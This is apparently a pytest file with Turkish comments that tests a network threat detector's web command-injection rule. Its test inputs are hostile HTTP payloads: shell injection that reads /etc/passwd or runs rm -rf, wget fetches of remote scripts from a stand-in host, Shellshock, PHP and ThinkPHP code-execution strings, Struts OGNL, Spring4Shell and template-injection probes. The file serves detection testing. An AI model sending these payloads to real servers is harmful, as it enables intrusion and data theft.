# tests/test_command_injection.py
"""Web üzerinden komut çalıştırma denemesi: SEC-CMDI-001."""
import pytest

import config
from modules.app_layer.http import read_http
from modules.models import PacketInfo, ThreatFinding, ThreatSeverity
from modules.threat_detector import ThreatDetector

T0 = 1_700_000_000.0
ATTACKER, SERVER = "203.0.113.5", "192.168.1.80"


def _packet(payload: bytes, offset=0.0, *, src=ATTACKER, dst=SERVER, sport=40000, dport=80, **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": ":" in src,
        "network_protocol": "IPv6" if ":" in src else "IPv4", "transport_protocol": "TCP",
        "application_protocol": "HTTP", "length": len(payload) + 54, "src_port": sport, "dst_port": dport,
        "tcp_flags": "PA", "app": read_http(payload),
    }
    return PacketInfo(**(fields | overrides))


def _get(target: str, offset=0.0, *, agent="Mozilla/5.0 (X11; Linux x86_64)", **kwargs) -> PacketInfo:
    return _packet(f"GET {target} HTTP/1.1\r\nHost: a.test\r\nUser-Agent: {agent}\r\n\r\n".encode(), offset, **kwargs)


def _post(body: str, offset=0.0, *, target="/form", **kwargs) -> PacketInfo:
    return _packet(f"POST {target} HTTP/1.1\r\nHost: a.test\r\n\r\n{body}".encode(), offset, **kwargs)


def _reply(status: int, offset: float, *, src=ATTACKER, dst=SERVER, sport=40000) -> PacketInfo:
    """`src` isteği gönderen istemcidir; yanıt ona gider."""
    return _packet(f"HTTP/1.1 {status} X\r\n\r\n".encode(), offset, src=dst, dst=src, sport=80, dport=sport)


ATTEMPT = "/ping?ip=127.0.0.1;cat+/etc/passwd"
SEPARATED, SHORT = "Ayraçla eklenmiş komut", "Ayraçla eklenmiş kısa komut"


def _findings(packets) -> list[ThreatFinding]:
    return [f for f in ThreatDetector().detect(packets) if f.rule_id == "SEC-CMDI-001"]


@pytest.mark.parametrize(("target", "technique"), [
    (ATTEMPT, SEPARATED),
    ("/ping?ip=1|whoami", SEPARATED),
    ("/ping?ip=1%26%26/usr/bin/whoami", SEPARATED),
    ("/ping?ip=1;cat${IFS}/etc/passwd", SEPARATED),
    ("/ping?ip=1%0Acat%20/etc/passwd", SEPARATED),
    ("/ping?ip=1%253Bsleep%25205", SEPARATED),
    ("/x?c=$(wget+http://198.51.100.7/a.sh)", SEPARATED),
    ("/x?c=a;cd+/tmp;rm+-rf+*", SEPARATED),
    ("/cgi-bin/x;wget%20198.51.100.7/bot", SEPARATED),
    ("/ping?ip=127.0.0.1;id", SHORT),
    ("/ping?ip=;ls+-la", SHORT),
    ("/x?c=a$(id)", SHORT),
    ("/i.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "PHP ayarı ekleme"),
    ("/?s=index/invokefunction&function=call_user_func_array&vars[0]=system", "Çatı açığıyla kod çalıştırma"),
])
def test_command_structures(target, technique):
    [finding] = _findings([_get(target)])

    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["attack_techniques"] == [technique]


def test_shellshock_in_user_agent():
    [finding] = _findings([_get("/cgi-bin/s", agent="() { :; }; /bin/bash -c 'id'")])

    assert finding.evidence["attack_techniques"] == ["Shellshock"]


@pytest.mark.parametrize("target", [
    "/s?q=apple;+cat+food", "/s?q=cat+/etc/passwd+nedir", "/api?fields=name;id", "/api?prop=info|id",
    "/s?q=R%26D", "/s?q=salt+%26+more", "/s?a=1&ls=2&id=3", "/x;jsessionid=12AB", "/s?q=a+||+b", "/s?q=sleep+8+hours",
])
def test_ordinary_requests_are_silent(target):
    assert _findings([_get(target), _reply(200, 1)]) == []


def test_indonesian_browser_language_is_silent():
    assert _findings([_get("/", agent="Mozilla/5.0 (Linux; U; Android 2.3; id; GT-S5360) AppleWebKit/533.1")]) == []


@pytest.mark.parametrize("body", [
    '{"script": "cd /srv && curl https://x.test/a.tgz"}',
    '{"comment": "Bunun yerine `cat /etc/hosts` dene"}',
    "text=" + "yazı " * config.WEB_PROSE_WORD_COUNT + ";cat /etc/passwd",
])
def test_documentation_and_build_scripts_are_low(body):
    [finding] = _findings([_post(body), _reply(200, 1)])

    assert finding.severity is ThreatSeverity.LOW


def test_form_body_is_read():
    [finding] = _findings([_post("ip=127.0.0.1%3Bwhoami&Submit=Go")])

    assert finding.severity is ThreatSeverity.MEDIUM


def test_weak_trace_does_not_hide_a_real_attempt():
    weak = _post('{"comment": "Bunun yerine `cat /etc/hosts` dene"}')

    [finding] = _findings([weak, _reply(200, 1), _get(ATTEMPT, 2)])

    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["request_count"] == 1


@pytest.mark.parametrize(("status", "severity"), [
    (200, ThreatSeverity.HIGH), (302, ThreatSeverity.MEDIUM), (404, ThreatSeverity.MEDIUM),
    (500, ThreatSeverity.MEDIUM),
])
def test_severity_follows_the_reply(status, severity):
    assert _findings([_get(ATTEMPT), _reply(status, 1)])[0].severity is severity


def test_evidence_is_complete():
    packets = [_get(ATTEMPT), _reply(200, 1), _get("/temiz", 2), _reply(200, 3), _get("/ping?ip=1|whoami", 4)]

    [finding] = _findings(packets)

    assert (finding.source, finding.destination, finding.timestamp) == (ATTACKER, SERVER, T0)
    assert finding.evidence == {
        "request_count": 2, "success_status_count": 1, "response_statuses": ["200 (1 kez)"],
        "attack_techniques": [SEPARATED], "web_hosts": ["a.test"],
        "sampled_requests": ["GET /ping [sorgu] 127.0.0.1;cat /etc/passwd", "GET /ping [sorgu] 1|whoami"],
        "first_seen_epoch": T0, "last_seen_epoch": T0 + 4,
    }
    assert "kanıtlamaz" in finding.description


def test_one_finding_per_pair():
    packets = [_get(ATTEMPT, i, sport=40000 + i) for i in range(50)]
    packets.append(_get(ATTEMPT, 60, dst="192.168.1.81"))

    assert [f.destination for f in _findings(packets)] == [SERVER, "192.168.1.81"]


def test_reply_and_untimed_packets_are_ignored():
    assert _findings([_reply(200, 1)]) == []
    assert _findings([_get(ATTEMPT, epoch_time=0.0)]) == []


def test_ipv6():
    [finding] = _findings([_get(ATTEMPT, src="2001:db8::5", dst="2001:db8::80")])

    assert finding.source == "2001:db8::5"


STRUTS, SPRING, SSTI = "Struts ifadesi (OGNL)", "Sınıf yükleyicisine erişim (Spring4Shell)", "Şablon enjeksiyonu (SSTI)"
OGNL = "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id')}"
SPRING_FIELD = "class.module.classLoader.resources.context.parent.pipeline.first.pattern"


def _typed(content_type: str) -> PacketInfo:
    return _packet(f"POST /a.action HTTP/1.1\r\nHost: a.test\r\nContent-Type: {content_type}\r\n\r\nx=1".encode())


@pytest.mark.parametrize(("packet", "technique"), [
    (_typed(OGNL), STRUTS),
    (_get("/%25%7B%23a%3D1%7D/x.action"), STRUTS),
    (_get("/x?redirect:%24%7B%23req%3D%23context.get('a')%7D"), STRUTS),
    (_get("/x?n=%40org.apache.struts2.ServletActionContext%40getRequest()"), STRUTS),
    (_post(f"{SPRING_FIELD}=%25%7Bc2%7Di"), SPRING),
    (_get("/x?class.classLoader.URLs[0]=http://198.51.100.7/a.jar"), SPRING),
    (_post("class%5Bmodule%5D.classLoader.x=1"), SPRING),
    (_get("/ara?q=%7B%7B7*7%7D%7D"), SSTI),
    (_get("/ara?q=%24%7B191*7%7D"), SSTI),
    (_get("/ara?q=%3C%25%3D+7*7+%25%3E"), SSTI),
    (_post('{"ad": "{{7*\'7\'}}"}'), SSTI),
    (_get("/ara?q=%7B%7Bx.__class__.__mro__[1].__subclasses__()%7D%7D"), SSTI),
])
def test_framework_and_template_attacks(packet, technique):
    [finding] = _findings([packet])

    assert finding.evidence["attack_techniques"] == [technique]
    assert finding.severity is ThreatSeverity.MEDIUM


@pytest.mark.parametrize("packet", [
    _typed("multipart/form-data; boundary=----WebKit{7MA4}"),
    _typed('application/json; profile="{ornek}"'),
    _get("/x?tpl=%7B%7Bfiyat*2%7D%7D&u=%24%7Bad%7D&v=%24%7B%23liste%7D"),
    _get("/x?renk=%23a%3D1&css=%7Bwidth:7*7%7D"),
    _get("/x?class=module&classLoader=evet&subclass.name=a"),
    _get("/x?e=ali@java.lang.com&f=__init__.py&g=self.__class__.__name__"),
    _post("mesaj=2*3 kac eder"),
    _post("class=classLoader nedir"),
])
def test_ordinary_braces_and_names_are_silent(packet):
    assert _findings([packet]) == []


def test_template_example_in_a_long_article_is_only_low():
    text = "Bu saldiriyi deneyen kisi once arama kutusuna su ifadeyi yazar ve sayfada kirk dokuz gorur {{7*7}}"
    assert [f.severity for f in _findings([_post(f"yazi={text}")])] == [ThreatSeverity.LOW]
